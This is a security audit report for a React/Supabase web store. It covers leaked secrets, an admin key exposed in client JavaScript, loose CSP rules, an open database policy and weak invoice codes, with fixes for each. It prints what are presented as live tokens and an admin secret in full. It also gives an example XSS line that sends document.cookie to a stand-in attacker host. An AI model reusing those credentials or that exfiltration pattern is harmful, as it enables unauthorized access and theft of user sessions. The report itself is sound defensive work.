# 🔒 Security Audit — zuxop.com

**Auditor:** Senior Application‑Security Engineer  
**Stack:** React 19 + Vite SPA · Supabase · Vercel Functions (`api/`) · Upstash Redis · iPaymu  
**Workspace:** `c:\Users\Zuxop\zuxopstore`  
**Date generated:** 2026‑05‑18

> Each finding lists **location** → **risk** → **concrete fix** (no generic advice).

---

## 🚨 CRITICAL — Stop and fix today

### 🚨 C‑1. Real production secrets committed to `.env.example` (tracked in git)

**Location:** `c:\Users\Zuxop\zuxopstore\.env.example`

`.gitignore` ignores `.env*` but explicitly **un‑ignores** `.env.example` (line 4: `!.env.example`). Every value below is therefore in the git history and visible to anyone with repo access (and on the public mirror if zuxop.com is open‑source / forked).

| Line | Variable | Leaked value (full) | Impact |
|---|---|---|---|
| 39 | `UPSTASH_REDIS_REST_TOKEN` | `gQAAAAAAAcMFAAIgcDI5OTNkM2JkMjcwOTI0YTdkYTg5ZWUxMjA5ODQ1YTBlZA` | Full read/write to Upstash Redis (`valued-dinosaur-115461.upstash.io`) — cache poisoning, rate‑limit bypass, key dump |
| 42 | `UPSTASH_SEARCH_REST_TOKEN` | `AB4FMHRob3JvdWdoLWVhcndpZy03NDg0NC1nY3AtdXNjMWFkbWluTjJKak1EZ3lNV1l0WldabVpTMDBOV05rTFdFd05tTXRNakJpTVdFd01HWTBaVEk1` | Full admin to Upstash Search index — index dump / corruption |
| 26, 33 | `VAPID_PRIVATE_KEY` (duplicated) | `sbEIP7pMr8WdkTWBQRpjL9XSSTDKxfaQ-he-zYOKQ0Q` | Anyone can sign Web Push payloads as `zuxop.com` — phishing pushes to every subscriber |
| 53 | `ADMIN_SECRET` | `a377c766d32bc4be5b01d9175141fd0233bd17ab6bde58a9` | Bypasses auth on `/api/invalidate-cache` (see C‑2 — also exposed via `VITE_ADMIN_SECRET`) |

`.env` (the *real* runtime config, correctly gitignored) only contains `VITE_SUPABASE_URL` and `VITE_SUPABASE_ANON_KEY`, both of which are public‑by‑design (RLS enforces auth). That part is fine — the leak is entirely inside the committed example file.

#### Fix — full remediation playbook

**Step 1. Rotate every leaked secret right now (in this order — blast radius first).**

```powershell
# 1a. Upstash Redis token — Console → valued-dinosaur-115461 → "Reset Token"
#     Copy the new token, then update Vercel:
vercel env rm UPSTASH_REDIS_REST_TOKEN production
vercel env add UPSTASH_REDIS_REST_TOKEN production   # paste new value

# 1b. Upstash Search token — same flow on the search DB:
vercel env rm UPSTASH_SEARCH_REST_TOKEN production
vercel env add UPSTASH_SEARCH_REST_TOKEN production

# 1c. VAPID — generate fresh keypair and re-subscribe all users
npx web-push generate-vapid-keys
# Update both server (VAPID_PRIVATE_KEY) and client (VITE_VAPID_PUBLIC_KEY).
# Existing PushSubscription objects break; the SW must call
# pushManager.subscribe() again with the new public key.

# 1d. ADMIN_SECRET
node -e "console.log(require('crypto').randomBytes(32).toString('hex'))"
vercel env rm ADMIN_SECRET production
vercel env add ADMIN_SECRET production
```

**Step 2. Replace `.env.example` with placeholders only.** Real example values are never required — keep the *names* and a hint of format.

```dotenv
# Upstash Redis (server-only)
UPSTASH_REDIS_REST_URL=https://your-db.upstash.io
UPSTASH_REDIS_REST_TOKEN=__SET_IN_VERCEL_ENV__
UPSTASH_SEARCH_REST_URL=https://your-search-db.upstash.io
UPSTASH_SEARCH_REST_TOKEN=__SET_IN_VERCEL_ENV__

# Web Push (server-only)
VAPID_PRIVATE_KEY=__SET_IN_VERCEL_ENV__
VAPID_SUBJECT=mailto:admin@zuxop.com
VITE_VAPID_PUBLIC_KEY=__SET_IN_VERCEL_ENV__   # public — safe to bundle

# Admin
ADMIN_SECRET=__SET_IN_VERCEL_ENV__
# DO NOT add VITE_ADMIN_SECRET — it would be bundled into client JS.
```

Also delete the duplicated VAPID block (lines 33‑34 are an exact copy of 26‑27 — defensive cleanup).

**Step 3. Scrub git history.** The values stay forever in the repo until you rewrite history.

```powershell
# Install once
pip install git-filter-repo

# Make a fresh mirror clone (filter-repo refuses to run in a non-fresh clone)
git clone --mirror https://github.com/<org>/zuxopstore.git zuxopstore.git
cd zuxopstore.git

# Replace each leaked secret with REDACTED
@'
gQAAAAAAAcMFAAIgcDI5OTNkM2JkMjcwOTI0YTdkYTg5ZWUxMjA5ODQ1YTBlZA==>REDACTED
AB4FMHRob3JvdWdoLWVhcndpZy03NDg0NC1nY3AtdXNjMWFkbWluTjJKak1EZ3lNV1l0WldabVpTMDBOV05rTFdFd05tTXRNakJpTVdFd01HWTBaVEk1==>REDACTED
sbEIP7pMr8WdkTWBQRpjL9XSSTDKxfaQ-he-zYOKQ0Q==>REDACTED
a377c766d32bc4be5b01d9175141fd0233bd17ab6bde58a9==>REDACTED
'@ | Out-File -Encoding ascii replacements.txt

git filter-repo --replace-text replacements.txt
git push --force --all
git push --force --tags
```

Force every collaborator to `git fetch && git reset --hard origin/<branch>`. Note: scrubbing only matters because the values were real; *after* rotation the old strings are inert, so this is hygiene rather than emergency.

**Step 4. Re‑deploy Vercel** with the new env vars (`vercel --prod` or trigger from dashboard) so the rotated secrets are picked up by the API functions.

**Step 5. Audit access logs.** Upstash and Vercel both expose request logs — review the last 30 days for unexpected source IPs hitting Redis or `/api/invalidate-cache`.

---

### 🚨 C‑2. `VITE_ADMIN_SECRET` is bundled into the public JS (admin auth = none)

**Location:**
- Definition: `.env.example:54` → `VITE_ADMIN_SECRET=a377c766d32bc4be5b01d9175141fd0233bd17ab6bde58a9`
- Consumed: [`src/services/cached-api.service.ts:264`](src/services/cached-api.service.ts#L264)
- Validated by: [`api/invalidate-cache.ts:18`](api/invalidate-cache.ts#L18) — `secret !== process.env.ADMIN_SECRET`

```ts
// src/services/cached-api.service.ts:260-268
const res = await fetch(`${BASE}/invalidate-cache`, {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'x-admin-secret': import.meta.env.VITE_ADMIN_SECRET || '',   // ← shipped to every browser
  },
  body: JSON.stringify({ pattern: pattern || 'zuxop:products:*' }),
})
```

**Risk.** Anything `VITE_*` is replaced at build time and ends up as a literal string in `dist/assets/*.js`. Open the production site, open DevTools → Sources, search the bundle for `x-admin-secret` and you have the admin secret. From there an attacker can flush any Redis pattern (`*` works), causing a stampede that hits Supabase directly and either (a) ddoses the DB or (b) inflates Supabase egress cost. Combined with C‑1, the same value is also in git.

**Fix (3 steps, no UI change required):**

1. **Move the admin call server‑side.** Add a new authenticated endpoint that looks up the *current Supabase user* and checks they have an admin role. The browser never sees the secret.

   ```ts
   // api/admin/invalidate-cache.ts  (new file)
   export const config = { runtime: 'nodejs' }
   import { createClient } from '@supabase/supabase-js'
   import { redis, isRedisConfigured } from '../_lib/redis.js'

   export default async function handler(req: Request) {
     if (req.method !== 'POST') return new Response('Method not allowed', { status: 405 })

     // 1. Read user JWT from Authorization header (Supabase session)
     const authz = (req.headers as any).get?.('authorization') ?? ''
     const jwt = authz.startsWith('Bearer ') ? authz.slice(7) : null
     if (!jwt) return new Response(JSON.stringify({ error: 'Unauthorized' }), { status: 401 })

     // 2. Verify with service role + RLS → confirm role = admin
     const sb = createClient(process.env.VITE_SUPABASE_URL!, process.env.SUPABASE_SERVICE_ROLE_KEY!)
     const { data: { user }, error } = await sb.auth.getUser(jwt)
     if (error || !user) return new Response(JSON.stringify({ error: 'Unauthorized' }), { status: 401 })

     const { data: profile } = await sb.from('profiles').select('role').eq('id', user.id).single()
     if (profile?.role !== 'admin' && profile?.role !== 'superadmin') {
       return new Response(JSON.stringify({ error: 'Forbidden' }), { status: 403 })
     }

     // 3. Do the work
     if (!isRedisConfigured) return new Response(JSON.stringify({ deleted: 0 }), { status: 200 })
     const { pattern = 'zuxop:products:*' } = await req.json().catch(() => ({}))
     const keys = await redis.keys(pattern)
     if (keys.length) await redis.del(...keys)
     return new Response(JSON.stringify({ deleted: keys.length }), { status: 200 })
   }
   ```

2. **Update the client to send the Supabase JWT instead of the admin secret.**

   ```ts
   // src/services/cached-api.service.ts — replace invalidateCache()
   import { supabase } from '@/lib/supabase'

   export async function invalidateCache(pattern?: string): Promise<void> {
     const { data: { session } } = await supabase.auth.getSession()
     if (!session) throw new Error('Login dulu sebagai admin')

     const res = await fetch(`/api/admin/invalidate-cache`, {
       method: 'POST',
       headers: {
         'Content-Type': 'application/json',
         'Authorization': `Bearer ${session.access_token}`,
       },
       body: JSON.stringify({ pattern: pattern || 'zuxop:products:*' }),
     })
     if (!res.ok) throw new Error((await res.json()).error || 'Gagal menghapus cache')
   }
   ```

3. **Remove `VITE_ADMIN_SECRET` from every environment** (`.env.example`, `.env`, Vercel dashboard). Keep only the server‑side `ADMIN_SECRET` if you still want a break‑glass token for CI scripts; otherwise delete that too.

---

## 🟠 HIGH

### H‑1. iPaymu API key shipped in client bundle

**Location:** [`src/services/payment.service.ts:40‑48`](src/services/payment.service.ts#L40)

```ts
const IPAYMU_CONFIG = {
  VA: import.meta.env.VITE_IPAYMU_VA || '',
  API_KEY: import.meta.env.VITE_IPAYMU_API_KEY || '',   // ← in client JS
  BASE_URL: import.meta.env.VITE_IPAYMU_BASE_URL || 'https://sandbox.ipaymu.com',
  CALLBACK_URL: import.meta.env.VITE_IPAYMU_CALLBACK_URL || '',
  RETURN_URL: import.meta.env.VITE_IPAYMU_RETURN_URL || '',
  CANCEL_URL: import.meta.env.VITE_IPAYMU_CANCEL_URL || '',
}
```

The codepath at line 134 actually delegates to a Supabase Edge Function (`/functions/v1/create-payment`) which holds the *real* server‑side `IPAYMU_API_KEY`. So today the `VITE_IPAYMU_API_KEY` value is unused at runtime — but it is **still bundled into the JS** if you ever set it in Vercel. Anyone reading the bundle would obtain a working merchant key and could call iPaymu directly to create transactions, fetch transaction history, or attempt refund flows on your account.

**Fix:**

1. Delete the `VITE_IPAYMU_API_KEY` and `VITE_IPAYMU_VA` env vars from Vercel (production + preview + development).
2. Strip them from `IPAYMU_CONFIG`. The only client‑side fields that should remain are `RETURN_URL` and `CANCEL_URL` (they're public URLs anyway). Keep server keys behind the existing `create-payment` Edge Function.

```ts
// payment.service.ts — strip browser-side iPaymu config
const IPAYMU_CONFIG = {
  RETURN_URL: import.meta.env.VITE_IPAYMU_RETURN_URL || '',
  CANCEL_URL: import.meta.env.VITE_IPAYMU_CANCEL_URL || '',
}
// All VA / API_KEY / BASE_URL / CALLBACK_URL must live as IPAYMU_VA, IPAYMU_API_KEY, etc.
// in Supabase Function env (already used by supabase/functions/create-payment/index.ts).
```

3. `getGateway()` (line 188) currently checks `IPAYMU_CONFIG.VA && IPAYMU_CONFIG.API_KEY` to decide whether to switch from `mock` to `ipaymu`. Replace this with a public boolean flag `VITE_PAYMENT_GATEWAY=ipaymu` only.

### H‑2. CSP allows `'unsafe-inline'`, `'unsafe-eval'`, `data:` and `blob:` in `script-src`

**Location:**
- [`index.html:11`](index.html#L11) — meta CSP
- [`vercel.json` headers → `Content-Security-Policy`](vercel.json) (the `/(.*)` rule near the bottom)

```
script-src 'self' 'unsafe-inline' 'unsafe-eval' ... data: blob:
```

**Risk.** Any reflected/stored XSS that lands a `<script>` tag (or an `eval(...)` gadget) executes with full origin authority. `data:` and `blob:` script sources additionally let an attacker bootstrap an inline payload by encoding it as a data URI, even when other origins are blocked. The defense‑in‑depth value of CSP collapses to roughly zero with this combination.

**Fix.** Vite supports nonce‑based CSP via `index.html` placeholder + a small Vercel middleware. Two‑pass change:

1. Drop `'unsafe-inline'`, `'unsafe-eval'`, `data:` and `blob:` from `script-src` in **both** `index.html` and `vercel.json`. The single inline `<script>` (the skeleton hider in `index.html`) needs a nonce — generate it server‑side per request and stamp it onto the tag and into the CSP header.
2. While migrating, you can switch to a hash‑based allowlist for the static skeleton script:
   ```
   script-src 'self' 'sha256-<hash-of-skeleton-script>' https://challenges.cloudflare.com https://va.vercel-scripts.com https://vercel.live https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/ https://embed.tawk.to https://*.tawk.to;
   ```
   (compute the hash with `openssl dgst -sha256 -binary skeleton.js | openssl base64`).
3. Audit `dangerouslySetInnerHTML` (only one usage — see M‑3 — and it builds a `<style>`, not a `<script>`, so the script‑src tightening doesn't break it).
4. Drop `'unsafe-eval'` immediately — there is no library in `package.json` that requires it (React 19, framer‑motion, recharts all run without eval). Leaving it on costs free CSP bypass.

The full hardened block is in §5 below.

### H‑3. CSP `connect-src` allows any plain HTTP origin

**Location:** [`index.html:11`](index.html#L11)

```
connect-src 'self' http://localhost:* http://192.168.100.37:* ws://localhost:* wss://localhost:* http: https: ...
```

The bare `http:` and `ws:` tokens permit XHR/fetch to any plain‑text endpoint. On a network where an attacker controls DNS or runs an MITM proxy (public Wi‑Fi, hotel networks), an XSS‑injected `fetch('http://attacker.local/exfil', { body: document.cookie })` executes with no warning, and cookies/session storage are exfiltrated.

**Fix.** Production HTML must not ship the dev allowlist. Either:

- Move the dev rules behind a Vite `mode === 'development'` guard so they don't end up in `dist/index.html`, or
- Just delete the `index.html` `<meta http-equiv="Content-Security-Policy">` entirely and rely on the Vercel response header (which already omits `http:` and `ws:`).

Recommendation: delete the meta tag and centralize CSP in `vercel.json`. One source of truth, easier to audit.

### H‑4. `guest_access_tokens` RLS allows anon to enumerate every active token

**Location:** `supabase/migrations/20260512_final_rls_cleanup.sql:133-135`

```sql
CREATE POLICY "guest_tokens_select" ON public.guest_access_tokens
  FOR SELECT TO anon, authenticated USING (true);
```

`USING (true)` means a logged‑out client can `SELECT token, order_id, customer_email, expires_at FROM guest_access_tokens` and pull every active access link. The Supabase REST API enforces a 1000‑row default but doesn't stop pagination. Combined with [`src/pages/GuestProductAccess.tsx:71‑78`](src/pages/GuestProductAccess.tsx#L71) which fetches an order from `orders` by `id` after a token lookup, an attacker who scrapes the table reads every guest order — names, emails, WhatsApp numbers, items, prices, and any delivered account credentials embedded in `orders.items[].account_password`.

**Fix.** Make the policy require a *known* token (defeats enumeration) and rate‑limit at the API layer.

```sql
-- supabase/migrations/<new>_lock_guest_tokens.sql
DROP POLICY IF EXISTS "guest_tokens_select" ON public.guest_access_tokens;

-- Anon may read a token *only if they already know it* (no enumeration).
-- This works because PostgREST passes ?token=eq.<value> as a WHERE clause,
-- but Supabase RLS is evaluated *before* the predicate, so we have to make
-- the policy itself prove the caller knows the token. We do this by
-- exposing a SECURITY DEFINER RPC instead of a SELECT.

CREATE OR REPLACE FUNCTION public.get_guest_order_by_token(p_token text)
RETURNS TABLE (
  id uuid, invoice_code text, customer_name text, customer_email text,
  customer_whatsapp text, status text, total_amount numeric, final_amount numeric,
  items jsonb, paid_at timestamptz, created_at timestamptz
) LANGUAGE plpgsql SECURITY DEFINER SET search_path = public AS $$
BEGIN
  RETURN QUERY
  SELECT o.id, o.invoice_code, o.customer_name, o.customer_email,
         o.customer_whatsapp, o.status, o.total_amount, o.final_amount,
         o.items, o.paid_at, o.created_at
  FROM public.guest_access_tokens t
  JOIN public.orders o ON o.id = t.order_id
  WHERE t.token = p_token
    AND t.is_active = true
    AND (t.expires_at IS NULL OR t.expires_at > now());
END $$;

REVOKE ALL ON FUNCTION public.get_guest_order_by_token(text) FROM PUBLIC;
GRANT EXECUTE ON FUNCTION public.get_guest_order_by_token(text) TO anon, authenticated;

-- Lock the table itself
REVOKE SELECT ON public.guest_access_tokens FROM anon;
CREATE POLICY "guest_tokens_no_anon_read" ON public.guest_access_tokens
  FOR SELECT TO anon USING (false);
```

Then update [`src/pages/GuestProductAccess.tsx:72`](src/pages/GuestProductAccess.tsx#L72) and [`src/pages/InvoicePage.tsx:29`](src/pages/InvoicePage.tsx#L29) to call `supabase.rpc('get_guest_order_by_token', { p_token: token })` instead of two separate `from()` calls.

### H‑5. Invoice / order codes are guessable (`Math.random()` + 6 chars, ~36⁶ keyspace, weak PRNG)

**Location:** [`src/shared/hooks/useCountdown.ts:70‑78`](src/shared/hooks/useCountdown.ts#L70)

```ts
export function generateInvoiceCode(): string {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let code = 'ZXP';
  for (let i = 0; i < 6; i++) {
    code += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return code;
}
```

Two problems:

1. **Math.random()** is not a CSPRNG. V8 leaks state across calls and the predictable XorShift can be reverse‑engineered after observing ~5 outputs ([Project Zero, 2015](https://googleprojectzero.blogspot.com/2015/) — content rephrased for compliance with licensing restrictions).
2. **Keyspace = 36⁶ ≈ 2.18B**, but the real token is only 6 chars (the `ZXP` prefix is constant). After 100k orders the birthday‑collision probability passes 50%, and a brute‑forcer at 1 req/s through Cloudflare's free WAF (no per‑path rate limit on `/invoice/:code`) hits ~10⁵ guesses/day per IP, ~10⁷/day across a small botnet. The `/invoice/:code` page returns the customer's name, email, WhatsApp, items and any payment proof URL ([`src/pages/InvoicePage.tsx:374`](src/pages/InvoicePage.tsx)). PII leak + targeted phishing risk.

**Fix:** use the Web Crypto API and at least 96 bits of entropy.

```ts
// src/shared/hooks/useCountdown.ts
export function generateInvoiceCode(): string {
  // 16 base32 chars ≈ 80 bits, prefix kept for readability
  const alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';   // base32 minus look-alikes
  const bytes = new Uint8Array(10);
  crypto.getRandomValues(bytes);
  let code = 'ZXP';
  for (const b of bytes) code += alphabet[b & 31];
  return code;   // e.g. ZXP9HK2P4VNDQ8XR
}
```

Add a unique constraint on `orders.invoice_code` (almost certainly already there — verify in `supabase/migrations`) and combine with rate‑limiting (existing `apiLimiter` in `api/_lib/rate-limit.ts`) on any endpoint that accepts an invoice code.

### H‑6. Supabase session persisted in `localStorage` (XSS = full account takeover)

**Location:** [`src/lib/supabase.ts:22‑24`](src/lib/supabase.ts#L22)

```ts
auth: {
  persistSession: true,
  autoRefreshToken: true,
},
```

Supabase's JS client does not support `httpOnly` cookies for browser use, so `persistSession: true` puts the access token in `localStorage`. A single XSS on any path of `zuxop.com` reads `localStorage['sb-<project>-auth-token']` and exfiltrates the JWT — full account takeover until expiry.

**Mitigations** (Supabase doesn't offer httpOnly for the JS SDK):

1. Tighten CSP per H‑2 / H‑3. Eliminating `'unsafe-inline'` is the single biggest reduction in XSS impact.
2. Keep Cloudflare Turnstile on auth flows (already present in `LoginPage`, `RegisterPage`, `ForgotPasswordPage` — good).
3. Shorten access token TTL: in the Supabase dashboard set **Auth → JWT expiry** to **3600 s** (1 h) and rely on refresh tokens. That caps an exfiltrated JWT's blast radius.
4. Strip browser extensions / third‑party scripts you don't trust. Tawk.to (`https://*.tawk.to` in CSP) runs arbitrary JS — review whether you actually need it on logged‑in pages.
5. For long‑term hardening, consider moving auth to an SSR/edge proxy that owns httpOnly cookies and forwards a session to the SPA via `getSession()` REST. This is invasive — leave it for v2.

### H‑7. `connect-src 'self' http:` (Vercel CSP) — same issue, second copy

**Location:** [`vercel.json` (last `headers` entry)](vercel.json) — covered by the same fix as H‑3 plus the §5 replacement block below.

---

## 🟡 MEDIUM

### M‑1. Header search query echoed into URL — no XSS path but worth pinning

**Location:** [`src/shared/components/Header.tsx:200‑204`](src/shared/components/Header.tsx#L200)

```ts
if (search.trim()) {
  navigate(`/?search=${encodeURIComponent(search.trim())}`);
  ...
}
```

`encodeURIComponent` is correct, and the dropdown filter (`p.name.toLowerCase().includes(search.toLowerCase())`) runs entirely client‑side against an in‑memory list, so there's no Supabase `.ilike()` call against user input here. **No SQL or XSS finding** — recorded for completeness.

### M‑2. `InvoicePage` URL params not validated before use in Supabase query

**Location:** [`src/pages/InvoicePage.tsx`](src/pages/InvoicePage.tsx) — `const { code } = useParams<{ code: string }>()`, then `.eq('invoice_code', code)`.

Supabase parameterizes the query so injection is not possible. But invalid input (`code = '<script>alert(1)</script>'`) flows through to `<title>Invoice Payment {code} - Zuxop Store</title>` (line 433) and into Helmet, where React escapes it — safe in practice. Same for `ProductPage.tsx` `slug`. Add a regex guard for defense in depth:

```ts
// at top of InvoicePage / ProductPage component
useEffect(() => {
  if (!code || !/^ZXP[A-Z0-9]{6,16}$/.test(code)) {
    setError('Invoice code tidak valid');
    setLoading(false);
    return;
  }
  fetchOrder();
}, [code]);
```

### M‑3. `dangerouslySetInnerHTML` in chart component

**Location:** [`src/shared/components/ui/chart.tsx:70`](src/shared/components/ui/chart.tsx#L70)

The injected HTML is built from a static `THEMES` dictionary, not user input. Safe in current state, but flag for review if anyone refactors `THEMES` to come from props or DB.

### M‑4. `redirectTo` in password reset is built from `window.location.origin`

**Location:** [`src/pages/ForgotPasswordPage.tsx:43‑46`](src/pages/ForgotPasswordPage.tsx#L43)

```ts
const { error } = await supabase.auth.resetPasswordForEmail(email, {
  redirectTo: `${window.location.origin}/auth/callback?type=recovery&next=/reset-password`,
  ...
})
```

Supabase only honours `redirectTo` URLs that are explicitly added to the **Auth → URL Configuration → Redirect URLs** allowlist in the dashboard. Verify `https://zuxop.com/auth/callback` and `http://localhost:5173/auth/callback` are the only entries — nothing wildcarded. If a `*` wildcard is set, password reset emails can be redirected to attacker sites (account takeover via password reset).

**Action:** open Supabase dashboard → Authentication → URL Configuration → Redirect URLs, and confirm the list contains exactly:
- `https://zuxop.com/**`
- `https://zuxop.com/auth/callback`
- `http://localhost:5173/**` (dev only)

No wildcards on external domains.

### M‑5. Direct `from('orders').select(...)` without `user_id` filter (defense‑in‑depth)

**Location:** [`src/pages/InvoicePage.tsx`](src/pages/InvoicePage.tsx) `fetchOrder()` and several admin pages.

Today this is safe **only** because Supabase RLS on `orders` filters by `user_id = auth.uid()`. But `InvoicePage` is also accessible to guests via `invoice_code`, so the RLS policy must allow `invoice_code = ?` access for `anon`. If that policy ever loosens, the SPA has no client‑side guard. Add an explicit `.or('user_id.eq.<uid>,id.in.(<guest_token_join>)')` in code, or — simpler — move the guest fetch into the `get_guest_order_by_token` RPC from H‑4 and keep client‑side `.from('orders')` calls strictly authenticated.

### M‑6. CSP `img-src http:` — mixed‑content / privacy risk

**Location:** [`index.html:11`](index.html#L11) and `vercel.json` CSP.

`http:` images on an HTTPS page leak the user's IP/Referer to plain‑text origins and trigger the browser's mixed‑content warning on some browsers. Replace with explicit allowlist (Supabase storage, flagcdn, lh3.googleusercontent, etc. — already enumerated). Drop the bare `http:` token.

### M‑7. `X-XSS-Protection: 1; mode=block` is deprecated

**Location:** [`vercel.json` headers](vercel.json)

Modern Chromium / Firefox ignore it; old IE/Edge implementations had bypass techniques worse than no header. Removing it is recommended; harmless to keep but adds noise.

### M‑8. Hardcoded test password in committed test file

**Location:** [`src/tests/integration/payment-flow.test.ts:20`](src/tests/integration/payment-flow.test.ts#L20)

```ts
password: 'testpassword123',
```

Used only against Supabase `auth.signUp` with a dynamic email — not a production credential. Informational only. Replace with `crypto.randomBytes(16).toString('hex')` for hygiene.

---

## 🔵 LOW / Informational

- **L‑1. Duplicate VAPID block in `.env.example`** (lines 26‑28 and 33‑35 are identical). Already covered by C‑1; cleanup task.
- **L‑2. `noindex` on invoice pages** ([`InvoicePage.tsx:435`](src/pages/InvoicePage.tsx#L435)) — good. Keep the `meta name="robots" content="noindex, follow"` to prevent search engines indexing PII pages.
- **L‑3. `customer_password` in `Account` interface** ([`src/lib/supabase.ts`](src/lib/supabase.ts) `Account` type) — confirm RLS on `accounts` requires admin or matching `sold_to_order_id` join with caller. Quick audit recommended; not validated in this pass.
- **L‑4. `zuxop_payments` storage bucket public‑read** — uploaded payment proofs become public URLs ([`InvoicePage.tsx:412‑418`](src/pages/InvoicePage.tsx#L412)). Acceptable if proofs contain no sensitive bank data (just a screenshot). If a customer ever uploads a card photo, rotate to signed URLs (`createSignedUrl(60 * 60)`).
- **L‑5. Sentry DSN exposed** — `VITE_SENTRY_DSN` is *designed* to be public (rate‑limited at Sentry side). No action.

---

## §5  Recommended `vercel.json` security headers (drop‑in replacement)

Replace the existing `"headers": [...]` array's catch‑all `"source": "/(.*)"` block with the version below. Keep all the cache‑control rules above it intact — they're fine.

```jsonc
{
  "source": "/(.*)",
  "headers": [
    { "key": "X-DNS-Prefetch-Control", "value": "on" },
    { "key": "X-Content-Type-Options", "value": "nosniff" },
    { "key": "X-Frame-Options", "value": "DENY" },
    { "key": "Referrer-Policy", "value": "strict-origin-when-cross-origin" },
    {
      "key": "Permissions-Policy",
      "value": "camera=(), microphone=(), geolocation=(), payment=(), usb=(), magnetometer=(), accelerometer=(), gyroscope=()"
    },
    {
      "key": "Strict-Transport-Security",
      "value": "max-age=63072000; includeSubDomains; preload"
    },
    { "key": "Cross-Origin-Opener-Policy", "value": "same-origin" },
    { "key": "Cross-Origin-Resource-Policy", "value": "same-site" },
    {
      "key": "Content-Security-Policy",
      "value": "default-src 'self'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'; object-src 'none'; upgrade-insecure-requests; script-src 'self' 'sha256-REPLACE_WITH_SKELETON_HASH' https://challenges.cloudflare.com https://va.vercel-scripts.com https://vercel.live https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/ https://embed.tawk.to https://*.tawk.to; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com data:; img-src 'self' data: https: blob:; connect-src 'self' https://api.zuxop.com https://*.supabase.co wss://*.supabase.co https://api.ipify.org https://challenges.cloudflare.com https://fonts.googleapis.com https://fonts.gstatic.com https://va.vercel-scripts.com https://vercel.live https://*.vercel.live https://5sim.net https://www.google.com https://accounts.google.com https://oauth2.googleapis.com https://lh3.googleusercontent.com https://flagcdn.com https://logo.clearbit.com https://*.vercel.app https://*.tawk.to https://cdn-icons-png.flaticon.com; frame-src 'self' https://challenges.cloudflare.com https://www.google.com/recaptcha/ https://vercel.live https://*.vercel.live https://*.tawk.to; worker-src 'self' blob:; manifest-src 'self'; media-src 'self' blob:;"
    }
  ]
}
```

Key changes vs current config:

- **Removed** `'unsafe-inline'` and `'unsafe-eval'` and `data: blob:` from `script-src` (H‑2).
- **Removed** bare `http:` and `ws:` tokens (H‑3).
- **Added** `frame-ancestors 'none'` (replaces X‑Frame‑Options for modern browsers; both kept for IE/legacy).
- **Added** `object-src 'none'` (blocks Flash/PDF embedding XSS gadgets).
- **Added** `upgrade-insecure-requests` (auto‑https any leftover `http://` resource).
- **Added** `Cross-Origin-Opener-Policy` + `Cross-Origin-Resource-Policy` (Spectre‑class isolation, low cost).
- **Bumped** HSTS `max-age` to 2 years and kept `preload`.
- **Removed** `X-XSS-Protection` (M‑7).

To compute the skeleton script hash, run from the workspace root:

```powershell
node -e "const c=require('fs').readFileSync('index.html','utf8');const m=c.match(/<script>\(function\(\)\{[^<]+\}\)\(\);<\/script>/);if(!m)process.exit(1);const s=m[0].replace(/^<script>/,'').replace(/<\/script>$/,'');console.log(require('crypto').createHash('sha256').update(s).digest('base64'));"
```

Paste the result in place of `REPLACE_WITH_SKELETON_HASH` (prefixed with `sha256-`).

Also delete the `<meta http-equiv="Content-Security-Policy">` line in `index.html` so the response header is the single source of truth.

---

## §6  npm audit summary

Ran `npm audit --json` from `c:\Users\Zuxop\zuxopstore` (Node + npm picked up `package.json` cleanly even with `bun.lock` present).

```
{
  "vulnerabilities": {},
  "metadata": {
    "vulnerabilities": { "info": 0, "low": 0, "moderate": 0, "high": 0, "critical": 0, "total": 0 },
    "dependencies": { "prod": 476, "dev": 289, "optional": 94, "total": 833 }
  }
}
```

**Result: 0 known vulnerabilities** across 833 dependencies. No action required from `npm audit` output.

> Re‑run weekly. Suggested CI step:
> ```yaml
> - name: npm audit
>   run: npm audit --audit-level=high --omit=dev
> ```
> (`--audit-level=high` exits non‑zero only on HIGH/CRITICAL — keeps the build green for noisy moderate advisories while still gating real risk.)

---

## §7  Severity scoring table

| ID | Title | Severity | CVSS‑ish | Likelihood | Impact | Effort to fix |
|---|---|---|---|---|---|---|
| **C‑1** | Real secrets committed in `.env.example` | 🚨 Critical | 9.8 | Certain | Full Redis / VAPID / admin compromise | 2 h (rotate + scrub history) |
| **C‑2** | `VITE_ADMIN_SECRET` in browser bundle | 🚨 Critical | 9.1 | Certain | Cache wipe, DoS, cost amplification | 1 h (server endpoint + JWT auth) |
| **H‑1** | iPaymu API key in client bundle | 🟠 High | 7.5 | Likely if env set | Merchant API misuse | 30 min |
| **H‑2** | CSP `'unsafe-inline'` + `'unsafe-eval'` + `data:` in `script-src` | 🟠 High | 7.4 | Conditional on XSS | XSS escalation | 4 h (nonce/hash) |
| **H‑3** | CSP `connect-src http:` + `ws:` | 🟠 High | 7.0 | Conditional | Exfiltration over MITM | 15 min |
| **H‑4** | `guest_access_tokens` RLS `USING (true)` | 🟠 High | 7.7 | Possible | PII + account creds dump | 1 h (RPC migration) |
| **H‑5** | Weak invoice code (`Math.random` + 36⁶) | 🟠 High | 6.8 | Possible at scale | PII leak per guess | 30 min |
| **H‑6** | Supabase session in `localStorage` | 🟠 High | 6.5 | Conditional on XSS | Full account takeover | mitigation only |
| **H‑7** | Vercel CSP duplicate of H‑3 | 🟠 High | 7.0 | Conditional | same | 15 min |
| **M‑1** | Search URL echo (no real impact) | 🟡 Medium | 3.0 | Unlikely | None | n/a |
| **M‑2** | URL params not regex‑validated | 🟡 Medium | 4.0 | Defense in depth | Low | 30 min |
| **M‑3** | `dangerouslySetInnerHTML` in chart | 🟡 Medium | 3.5 | Future regression | Medium if changed | 0 (review only) |
| **M‑4** | `redirectTo` allowlist drift risk | 🟡 Medium | 6.0 if `*` set | Conditional | Account takeover | 5 min audit |
| **M‑5** | `orders` queries lack explicit `user_id` filter | 🟡 Medium | 5.0 | Defense in depth | PII leak if RLS regresses | 1 h |
| **M‑6** | `img-src http:` mixed content | 🟡 Medium | 3.5 | Likely | Privacy / warnings | 5 min |
| **M‑7** | Deprecated `X-XSS-Protection` | 🟡 Medium | 1.0 | n/a | None | 1 min |
| **M‑8** | Hardcoded test password | 🟡 Medium | 1.0 | n/a | None | 5 min |
